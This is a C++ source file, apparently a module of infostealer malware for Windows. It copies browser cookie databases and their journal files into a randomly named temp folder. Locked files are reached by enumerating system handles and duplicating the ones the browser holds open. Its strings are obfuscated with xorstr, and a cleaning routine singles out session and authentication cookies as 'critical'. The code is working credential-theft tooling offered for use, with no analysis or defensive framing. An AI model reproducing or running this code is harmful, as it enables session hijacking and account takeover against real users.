#include "browser/browser_utils.h"
#include <iostream>
#include <sstream>
#include <algorithm>
#include "xorstr.h"
#include "utils/utils.h"
#include "utils/zc_utils.h"

// --- NTAPI ---
#define SystemHandleInformation 16
#define STATUS_INFO_LENGTH_MISMATCH 0xC0000004

typedef struct _SYSTEM_HANDLE_TABLE_ENTRY_INFO_LITE {
    USHORT UniqueProcessId; USHORT CreatorBackTraceIndex; UCHAR ObjectTypeIndex;
    UCHAR HandleAttributes; USHORT HandleValue; PVOID Object; ULONG GrantedAccess;
} SYSTEM_HANDLE_TABLE_ENTRY_INFO_LITE;

typedef struct _SYSTEM_HANDLE_INFORMATION_LITE {
    ULONG NumberOfHandles; SYSTEM_HANDLE_TABLE_ENTRY_INFO_LITE Handles[1];
} SYSTEM_HANDLE_INFORMATION_LITE;

typedef NTSTATUS(NTAPI* pNtQuerySystemInformation)(ULONG, PVOID, ULONG, PULONG);

namespace fs = std::filesystem;

// --- String Utils ---

std::wstring s2ws_std(const std::string& str) {
    if (str.empty()) return std::wstring();
    int size_needed = MultiByteToWideChar(CP_UTF8, 0, &str[0], (int)str.size(), NULL, 0);
    std::wstring wstrTo(size_needed, 0);
    MultiByteToWideChar(CP_UTF8, 0, &str[0], (int)str.size(), &wstrTo[0], size_needed);
    return wstrTo;
}

std::wstring ToLower(std::wstring s) {
    std::transform(s.begin(), s.end(), s.begin(), ::towlower);
    return s;
}

std::string json_escape_std(const std::string& s) {
    std::ostringstream o;
    for (char c : s) {
        if (c == '"') o << "\\\""; else if (c == '\\') o << "\\\\";
        else if (c == '\b') o << "\\b"; else if (c == '\f') o << "\\f";
        else if (c == '\n') o << "\\n"; else if (c == '\r') o << "\\r";
        else if (c == '\t') o << "\\t";
        else if ((unsigned char)c < 0x20) o << ""; else o << c;
    }
    return o.str();
}

std::string clean_cookie_value(const std::string& name, const std::string& val) {
    if (val.empty()) return "";
    std::string clean = val;
    while (!clean.empty() && clean.back() == '\0') clean.pop_back();

    bool is_critical = false;
    std::string n = name;
    if (n.find("remix") != std::string::npos || n.find("Session_id") != std::string::npos ||
        n.find("sessionid") != std::string::npos || n.find("PHPSESSID") != std::string::npos ||
        n.find("JSESSIONID") != std::string::npos || n.find("token") != std::string::npos ||
        n.find("auth") != std::string::npos) {
        is_critical = true;
    }

    int binary_prefix_len = 0;
    for (size_t i = 0; i < clean.size(); i++) {
        unsigned char c = clean[i];
        bool is_good = (c >= '0' && c <= '9') || (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
            c == '.' || c == '-' || c == '_' || c == '=' || c == ':' || c == '/';
        if (!is_good) binary_prefix_len = i + 1;
        else {
            bool sequence_started = true;
            for (size_t k = 0; k < 5 && (i + k) < clean.size(); k++) {
                unsigned char c2 = clean[i + k];
                bool is_good2 = (c2 >= '0' && c2 <= '9') || (c2 >= 'a' && c2 <= 'z') || (c2 >= 'A' && c2 <= 'Z') || c2 == '.' || c2 == '-' || c2 == '_';
                if (!is_good2) { sequence_started = false; break; }
            }
            if (sequence_started && binary_prefix_len > 0) break;
        }
    }
    if (binary_prefix_len > 0 && binary_prefix_len < clean.size()) {
        if (is_critical || clean.size() > binary_prefix_len + 5) return clean.substr(binary_prefix_len);
    }
    return clean;
}

// --- File Utils ---

bool CopyFileViaMapping_Std(HANDLE hFile, const std::wstring& destPath) {
    DWORD fileSizeHigh = 0;
    DWORD fileSizeLow = GetFileSize(hFile, &fileSizeHigh);

    if (fileSizeLow == INVALID_FILE_SIZE && GetLastError() != NO_ERROR) {
        return false;
    }

    // Если файл пустой (0 байт) - создаем пустой файл
    if (fileSizeLow == 0 && fileSizeHigh == 0) {
        HANDLE hDest = CreateFileW(destPath.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hDest != INVALID_HANDLE_VALUE) {
            CloseHandle(hDest);
            return true;
        }
        return false;
    }

    HANDLE hMap = CreateFileMappingA(hFile, NULL, PAGE_READONLY, 0, 0, NULL);
    if (!hMap) return false;

    LPVOID pData = MapViewOfFile(hMap, FILE_MAP_READ, 0, 0, 0);
    if (!pData) { CloseHandle(hMap); return false; }

    bool res = false;
    HANDLE hDest = CreateFileW(destPath.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hDest != INVALID_HANDLE_VALUE) {
        DWORD bytesWritten;
        if (WriteFile(hDest, pData, fileSizeLow, &bytesWritten, NULL)) {
            res = true;
        }
        CloseHandle(hDest);
    }
    UnmapViewOfFile(pData);
    CloseHandle(hMap);
    return res;
}

bool CopyLockedFile_Std(const std::wstring& srcPath, const std::wstring& destPath) {
    HMODULE hNtDll = GetModuleHandleA("ntdll.dll");
    if (!hNtDll) return false;
    auto NtQuerySystemInformation = (pNtQuerySystemInformation)GetProcAddress(hNtDll, "NtQuerySystemInformation");
    if (!NtQuerySystemInformation) return false;

    ULONG size = 0x100000;
    PVOID buffer = malloc(size);
    NTSTATUS status;
    while ((status = NtQuerySystemInformation(SystemHandleInformation, buffer, size, &size)) == STATUS_INFO_LENGTH_MISMATCH) {
        free(buffer); size *= 2; buffer = malloc(size);
    }
    if (status < 0) { free(buffer); return false; }

    auto handleInfo = (SYSTEM_HANDLE_INFORMATION_LITE*)buffer;
    DWORD myPid = GetCurrentProcessId();
    bool copied = false;

    std::wstring searchPattern = ToLower(srcPath);
    size_t colonPos = searchPattern.find(L":");
    if (colonPos != std::wstring::npos) {
        searchPattern = searchPattern.substr(colonPos + 1);
    }

    for (ULONG i = 0; i < handleInfo->NumberOfHandles; i++) {
        auto& handleEntry = handleInfo->Handles[i];
        if (handleEntry.UniqueProcessId == myPid) continue;

        HANDLE hProcess = OpenProcess(PROCESS_DUP_HANDLE, FALSE, handleEntry.UniqueProcessId);
        if (!hProcess) continue;

        HANDLE hDup;
        if (DuplicateHandle(hProcess, (HANDLE)(uintptr_t)handleEntry.HandleValue, GetCurrentProcess(), &hDup, 0, FALSE, DUPLICATE_SAME_ACCESS)) {
            if (GetFileType(hDup) == FILE_TYPE_DISK) {
                wchar_t filePath[MAX_PATH * 2];
                if (GetFinalPathNameByHandleW(hDup, filePath, MAX_PATH * 2, 0) > 0) {
                    std::wstring wFilePath = ToLower(std::wstring(filePath));
                    if (wFilePath.find(searchPattern) != std::wstring::npos) {
                        if (CopyFileViaMapping_Std(hDup, destPath)) {
                            copied = true;
                            CloseHandle(hDup);
                            CloseHandle(hProcess);
                            break;
                        }
                    }
                }
            }
            CloseHandle(hDup);
        }
        CloseHandle(hProcess);
    }
    free(buffer);
    return copied;
}

std::string copy_db_with_wal(const std::string& srcPath) {
    if (!fs::exists(srcPath)) return "";

    std::string tempEnv = zc_utils::getEnvVar("TEMP");
    std::string baseName = generate_random_folder_name(8);
    std::string tempDir = tempEnv + xorstr("\\") + baseName;
    fs::create_directories(tempDir);

    std::string tempDb = tempDir + xorstr("\\cookies.db");
    std::wstring wSrc = s2ws_std(srcPath);
    std::wstring wDest = s2ws_std(tempDb);

    // 1. Copy Main DB
    bool dbCopied = false;
    if (CopyFileW(wSrc.c_str(), wDest.c_str(), FALSE)) {
        dbCopied = true;
    }
    else {
        if (CopyLockedFile_Std(wSrc, wDest)) {
            dbCopied = true;
        }
    }

    if (!dbCopied) {
        fs::remove_all(tempDir);
        return "";
    }

    // 2. Copy Journals (-wal, -shm, -journal)
    struct Ext { std::string s; std::wstring w; };
    std::vector<Ext> exts = {
        {xorstr("-wal"), L"-wal"},
        {xorstr("-shm"), L"-shm"},
        {xorstr("-journal"), L"-journal"}
    };

    for (const auto& ext : exts) {
        std::string sSrc = srcPath + ext.s;
        std::string sDest = tempDb + ext.s;

        std::wstring wSrcExt = s2ws_std(sSrc);
        std::wstring wDestExt = s2ws_std(sDest);

        if (!CopyFileW(wSrcExt.c_str(), wDestExt.c_str(), FALSE)) {
            CopyLockedFile_Std(wSrcExt, wDestExt);
        }
    }
    return tempDb;
}